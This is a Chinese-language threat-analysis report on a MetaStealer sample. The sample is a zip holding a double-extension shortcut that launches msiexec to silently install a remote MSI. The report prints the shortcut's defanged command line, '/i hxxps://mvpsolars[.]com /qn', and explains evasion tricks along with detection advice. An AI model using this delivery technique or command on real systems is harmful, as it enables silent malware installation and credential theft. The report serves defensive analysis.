# [sample] Windows 2025-10 MetaStealer（双扩展名快捷方式 msiexec.exe.lnk 远程静默安装实样 · c9392773）

* **攻击类型**：其他用户行为诱骗 · 双扩展名快捷方式与白名单安装器远程静默拉取（Initial Access / Execution / Defense Evasion） · 通过双扩展名伪装的压缩包快捷方式直接调用系统自带 `msiexec.exe` 的 `/i` 与 `/qn` 参数从远程 HTTPS 地址静默下载安装恶意载荷，全程绕过脚本解释器监控
* **活跃时间与地区**：2025-10-20 首次捕获归档（来源池：`local_malwarebazaar_mac`） · 面向 Windows 桌面端用户；原档案未披露具体受害国家、感染量与涉案金额
* **涉事软件与样本**：
  * **诱饵载体与内嵌成员**：交付压缩包 `msiexec.zip`（实测 `935` 字节），内含唯一快捷方式 `msiexec.exe.lnk`（实测 `1,372` 字节，SHA-256 `90e3cf0c99b2f1c409b58f9bc5bc5fa0dc23b1f118e0440d459a37ff52b76cc5`，目标指向 `C:\Windows\System32\msiexec.exe`）
  * **构建主机追踪指纹（静态提取自 LNK TrackerDataBlock 与 PropertyStoreDataBlock）**：主机名 `coordmesa-rg`、Azure AD / Entra ID SID `S-1-12-1-2576533562-1276152149-852435866-4023759643`（另含西语环境线索字段 `Aplicaci`）
  * **远程 MSI 端点（已去活）**：`hxxps://mvpsolars[.]com`
  * **恶意家族**：`MetaStealer`（原档案及归档标签 `yax.mole`）
  * **SHA-256**：`c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d`（原始归档包 SHA-256：`aa475fede4d1567712cc40129cabaa333d5ac76bc907a2cb6c73b9f43caefc72`，体积 `1,189` 字节）
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MetaStealer_c93927732655_c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MetaStealer_c93927732655537f.zip`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：通过压缩包内双扩展名快捷方式诱导双击

* **行为序列与强迫交互**：
  1. 攻击者以邮件或聊天附件形式投递单文件压缩包 `msiexec.zip`。
  2. 解压后呈现名为 `msiexec.exe.lnk` 的 Windows 快捷方式，利用系统默认隐藏 `.lnk` 后缀的特性将其展示为 `msiexec.exe`，诱导目标用户双击触发（本地样本不含网页登录框或密码弹窗界面）。
* **真实诱骗原话 / 界面文案**：

> **【诱饵压缩包与双扩展名快捷方式标识（提取自本地实样成员名）】**
> * `"msiexec.zip"` -> `"msiexec.exe.lnk"`（在隐藏 `.lnk` 扩展名视图下显示为 `"msiexec.exe"`）

#### 阶段 2：零脚本直接驱动系统 `msiexec.exe` 远程静默安装

* **行为序列与强迫交互**：
  1. 双击快捷方式后，直接由系统原生组件 `C:\Windows\System32\msiexec.exe` 启动，不经 `powershell.exe` 或 `cmd.exe` 中转。
  2. LNK 命令行参数（非标准对齐 UTF-16LE 存储）指定从远程地址 `hxxps://mvpsolars[.]com` 获取安装包，并附带 `/qn` 参数实施完全无界面静默安装。
  3. 静态分析边界说明：本地实样仅包含 `.zip` 与 `.lnk` 触发器，远端托管的二阶段 MSI 安装包未留存于本地；后续 `MetaStealer` 浏览器凭据、Cookie 与加密钱包窃取功能依据原档案情报记录。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Windows Shell Link（`.lnk`）静态结构摘要（提取自本地实样 `msiexec.exe.lnk`，非可执行配置锚点）**：

```text
Archive / Member : msiexec.zip (935 B) -> msiexec.exe.lnk (1,372 B, Magic 4c000000)
Target / WorkDir : C:\Windows\System32\msiexec.exe (RelPath: ..\Windows\System32\msiexec.exe) | WorkDir: C:\WINDOWS\system32
ShowCommand/Flags: SW_SHOWNORMAL (1) | Flags: 0x000800BB
Arguments (Defang): /i hxxps://mvpsolars[.]com /qn  (stored at unaligned UTF-16LE offset in LNK stream)
Tracker / SID    : MachineID=coordmesa-rg | AzureAD SID=S-1-12-1-2576533562-1276152149-852435866-4023759643
```

* **对抗原理与防御缓解**：
  * **对抗原理**：放弃调用受严密审计的脚本引擎，转而利用 `msiexec.exe` 内置的远程 HTTP 安装与 `/qn` 静默参数执行二阶段投放，规避 ScriptBlock 与 AMSI 扫描；同时以奇字节非对齐 UTF-16LE 布局隐藏参数并混投于跨平台压缩包池中。
  * **防御缓解**：LNK 解析器需支持非对齐字符串与附加属性块扫描，对携带远程公网 URL（`/i http`）且配合静默标志（`/qn` / `/quiet`）的 `msiexec` 快捷方式设置高危拦截；运行时阻断由 `explorer.exe` 直接派生带公网 URL 静默参数的 `msiexec.exe` 进程。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘实样静态核验整理）。
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d/](https://bazaar.abuse.ch/sample/c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d/)（来源池：`local_malwarebazaar_mac`；捕获日期：`2025-10-20`；归档标签：`yax.mole`）
  * **SHA-256**：`c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d`（原始归档包 SHA-256：`aa475fede4d1567712cc40129cabaa333d5ac76bc907a2cb6c73b9f43caefc72`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MetaStealer_c93927732655_c93927732655537fdb51a19ca7fe42f97bbe1adc9b4ce9e84d829d154d03358d.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MetaStealer_c93927732655537f.zip`
